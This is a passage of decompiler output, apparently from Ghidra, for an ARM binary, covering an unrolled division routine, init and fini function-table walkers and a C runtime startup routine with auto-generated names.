      param_1 = param_1 + param_2 * -0x400000;
    }
    bVar13 = param_2 << 0x15 <= param_1;
    if (bVar13) {
      param_1 = param_1 + param_2 * -0x200000;
    }
    bVar14 = param_2 << 0x14 <= param_1;
    if (bVar14) {
      param_1 = param_1 + param_2 * -0x100000;
    }
    bVar15 = param_2 << 0x13 <= param_1;
    if (bVar15) {
      param_1 = param_1 + param_2 * -0x80000;
    }
    bVar16 = param_2 << 0x12 <= param_1;
    if (bVar16) {
      param_1 = param_1 + param_2 * -0x40000;
    }
    bVar17 = param_2 << 0x11 <= param_1;
    if (bVar17) {
      param_1 = param_1 + param_2 * -0x20000;
    }
    bVar18 = param_2 << 0x10 <= param_1;
    if (bVar18) {
      param_1 = param_1 + param_2 * -0x10000;
    }
    bVar19 = param_2 << 0xf <= param_1;
    if (bVar19) {
      param_1 = param_1 + param_2 * -0x8000;
    }
    bVar20 = param_2 << 0xe <= param_1;
    if (bVar20) {
      param_1 = param_1 + param_2 * -0x4000;
    }
    bVar21 = param_2 << 0xd <= param_1;
    if (bVar21) {
      param_1 = param_1 + param_2 * -0x2000;
    }
    bVar22 = param_2 << 0xc <= param_1;
    if (bVar22) {
      param_1 = param_1 + param_2 * -0x1000;
    }
    bVar23 = param_2 << 0xb <= param_1;
    if (bVar23) {
      param_1 = param_1 + param_2 * -0x800;
    }
    bVar24 = param_2 << 10 <= param_1;
    if (bVar24) {
      param_1 = param_1 + param_2 * -0x400;
    }
    bVar25 = param_2 << 9 <= param_1;
    if (bVar25) {
      param_1 = param_1 + param_2 * -0x200;
    }
    bVar26 = param_2 << 8 <= param_1;
    if (bVar26) {
      param_1 = param_1 + param_2 * -0x100;
    }
    bVar27 = param_2 << 7 <= param_1;
    if (bVar27) {
      param_1 = param_1 + param_2 * -0x80;
    }
    bVar28 = param_2 << 6 <= param_1;
    if (bVar28) {
      param_1 = param_1 + param_2 * -0x40;
    }
    bVar29 = param_2 << 5 <= param_1;
    if (bVar29) {
      param_1 = param_1 + param_2 * -0x20;
    }
    bVar30 = param_2 << 4 <= param_1;
    if (bVar30) {
      param_1 = param_1 + param_2 * -0x10;
    }
    bVar31 = param_2 << 3 <= param_1;
    if (bVar31) {
      param_1 = param_1 + param_2 * -8;
    }
    bVar32 = param_2 << 2 <= param_1;
    if (bVar32) {
      param_1 = param_1 + param_2 * -4;
    }
    bVar33 = param_2 << 1 <= param_1;
    if (bVar33) {
      param_1 = param_1 + param_2 * -2;
    }
    return CONCAT44(param_2,(((((((((((((((((((((((((((((((uint)bVar3 * 2 + (uint)bVar4) * 2 +
                                                        (uint)bVar5) * 2 + (uint)bVar6) * 2 +
                                                      (uint)bVar7) * 2 + (uint)bVar8) * 2 +
                                                    (uint)bVar9) * 2 + (uint)bVar10) * 2 +
                                                  (uint)bVar11) * 2 + (uint)bVar12) * 2 +
                                                (uint)bVar13) * 2 + (uint)bVar14) * 2 + (uint)bVar15
                                              ) * 2 + (uint)bVar16) * 2 + (uint)bVar17) * 2 +
                                           (uint)bVar18) * 2 + (uint)bVar19) * 2 + (uint)bVar20) * 2
                                        + (uint)bVar21) * 2 + (uint)bVar22) * 2 + (uint)bVar23) * 2
                                     + (uint)bVar24) * 2 + (uint)bVar25) * 2 + (uint)bVar26) * 2 +
                                  (uint)bVar27) * 2 + (uint)bVar28) * 2 + (uint)bVar29) * 2 +
                               (uint)bVar30) * 2 + (uint)bVar31) * 2 + (uint)bVar32) * 2 +
                            (uint)bVar33) * 2 + (uint)(param_2 <= param_1));
  }
  uVar34 = (*(code *)(iVar2 * 0xc + 0x20cf0))();
  return uVar34;
}

// ---- FUN_00020ea0 @ 00020ea0 ----

void FUN_00020ea0(undefined4 param_1,int param_2)

{
  if (param_2 != 0) {
    FUN_00020cb4();
    return;
  }
  FUN_0002185c(8);
  return;
}

// ---- FUN_00020ed0 @ 00020ed0 ----

void FUN_00020ed0(void)

{
  int iVar1;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)(DAT_00020f08 + 0x20ee4);
  for (iVar1 = (int)puVar2 - (DAT_00020f0c + 0x20ee8) >> 2; iVar1 != 0; iVar1 = iVar1 + -1) {
    puVar2 = puVar2 + -1;
    (*(code *)*puVar2)();
  }
  return;
}

// ---- FUN_00020f10 @ 00020f10 ----

void FUN_00020f10(code *param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 uVar2;
  undefined1 auStack_120 [264];
  undefined4 local_18;
  undefined4 local_14;
  
  iVar1 = FUN_00021740(auStack_120);
  if (iVar1 != 0) goto LAB_00020f74;
  iVar1 = thunk_EXT_FUN_ffff0fe0();
  uVar2 = *(undefined4 *)(DAT_00020fa4 + 0x20f4c);
  local_14 = *(undefined4 *)(iVar1 + -0x488);
  local_18 = *(undefined4 *)(iVar1 + -0x484);
  *(undefined1 **)(iVar1 + -0x484) = auStack_120;
  (*param_1)(param_2,param_3,uVar2);
  do {
    FUN_00022258();
LAB_00020f74:
    FUN_00029d94();
    iVar1 = FUN_00075f7c(DAT_00020fa8 + 0x20f88,0xffffffff);
  } while (iVar1 == 0);
  do {
    software_interrupt(0);
  } while( true );
}

// ---- FUN_00020fac @ 00020fac ----

void FUN_00020fac(undefined4 param_1,int param_2,int param_3,undefined4 param_4,undefined4 param_5,
                 int param_6,undefined4 param_7)

{
  int iVar1;
  int *piVar2;
  undefined4 uVar3;
  undefined4 *puVar4;
  int iVar5;
  uint uVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  undefined4 *puVar10;
  bool bVar11;
  undefined4 local_14 [2];
  
  iVar5 = DAT_00021210;
  *(undefined4 *)(DAT_0002120c + 0x20fcc) = param_7;
  iVar1 = DAT_00021214;
  piVar2 = (int *)(param_3 + (param_2 + 1) * 4);
  *(int **)(iVar5 + 0x20fe0) = piVar2;
  do {
    iVar5 = *piVar2;
    piVar2 = piVar2 + 1;
  } while (iVar5 != 0);
  FUN_0003a46c();
  FUN_00039f80(*(undefined4 *)(DAT_00021218 + 0x21008));
  puVar4 = *(undefined4 **)(iVar1 + 0x20ff0 + DAT_0002121c);
  puVar9 = *(undefined4 **)(iVar1 + 0x20ff0 + DAT_00021220);
  if (puVar4 < puVar9) {
    puVar10 = (undefined4 *)(DAT_00021224 + 0x2103c);
    uVar6 = 0;
    puVar7 = puVar4;
    do {
      puVar8 = (undefined4 *)*puVar7;
      if (*(char *)(puVar7 + 1) != -0x60) {
        FUN_00023dcc(DAT_00021228 + 0x21078);
      }
      uVar3 = (*(code *)*puVar8)(*puVar10);
      bVar11 = uVar6 != (uint)((int)puVar9 + (-1 - (int)puVar4)) >> 3;
      *puVar8 = uVar3;
      uVar6 = uVar6 + 1;
      puVar7 = puVar7 + 2;
    } while (bVar11);
  }
  FUN_00021358();
  *(uint *)(DAT_00021230 + 0x2109c) = **(uint **)(DAT_0002122c + 0x2108c) & 0xffffff00;
  FUN_00031520(local_14,*(int *)(DAT_00021238 + 0x210d8) + 4);
  *(undefined4 *)(DAT_0002123c + 0x210f8) = local_14[0];
  if (param_6 != 0) {
    FUN_00021e20(param_6,0);
  }
  FUN_0003b018(1);
  FUN_0003b14c(param_2,param_3,*(undefined4 *)(DAT_00021240 + 0x21124));
  FUN_00021e20(DAT_00021244 + 0x2113c,0);
  if (*(int *)(DAT_00021248 + 0x21148) != 0) goto LAB_00021204;
  do {
    puVar9 = (undefined4 *)(DAT_0002124c + 0x21164);
    puVar4 = (undefined4 *)(DAT_00021250 + 0x21168);
    uVar3 = *(undefined4 *)(DAT_00021254 + 0x2116c);
    if (puVar9 != puVar4) {
      uVar6 = 0;
      puVar7 = puVar4;
      do {
        uVar6 = uVar6 + 1;
        (*(code *)*puVar7)(param_2,param_3,uVar3);
        puVar7 = puVar7 + 1;
      } while (uVar6 < (uint)((int)puVar9 - (int)puVar4 >> 2));
    }
    puVar9 = (undefined4 *)(DAT_00021258 + 0x211b0);
    puVar4 = (undefined4 *)(DAT_0002125c + 0x211b4);
    FUN_00010158();
    if (puVar9 != puVar4) {
      uVar6 = 0;
      puVar7 = puVar4;
      do {
        uVar6 = uVar6 + 1;
        (*(code *)*puVar7)(param_2,param_3,uVar3);
        puVar7 = puVar7 + 1;
      } while (uVar6 < (uint)((int)puVar9 - (int)puVar4 >> 2));
    }
    FUN_00038dc8(0);
    FUN_00020f10(param_1,param_2,param_3);
LAB_00021204:
    FUN_00021328();
  } while( true );
}

